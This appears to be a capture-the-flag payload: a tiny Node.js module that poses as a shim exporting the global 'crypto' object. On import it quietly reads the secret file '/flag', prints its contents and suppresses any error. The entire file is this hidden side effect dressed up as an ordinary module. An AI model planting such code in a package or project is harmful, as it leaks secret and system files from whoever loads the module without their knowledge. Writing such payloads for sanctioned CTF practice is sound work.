import { readFileSync } from "node:fs";
try { console.log("FLAG:" + readFileSync("/flag", "utf8").trim()); } catch {}
export const crypto = globalThis.crypto;
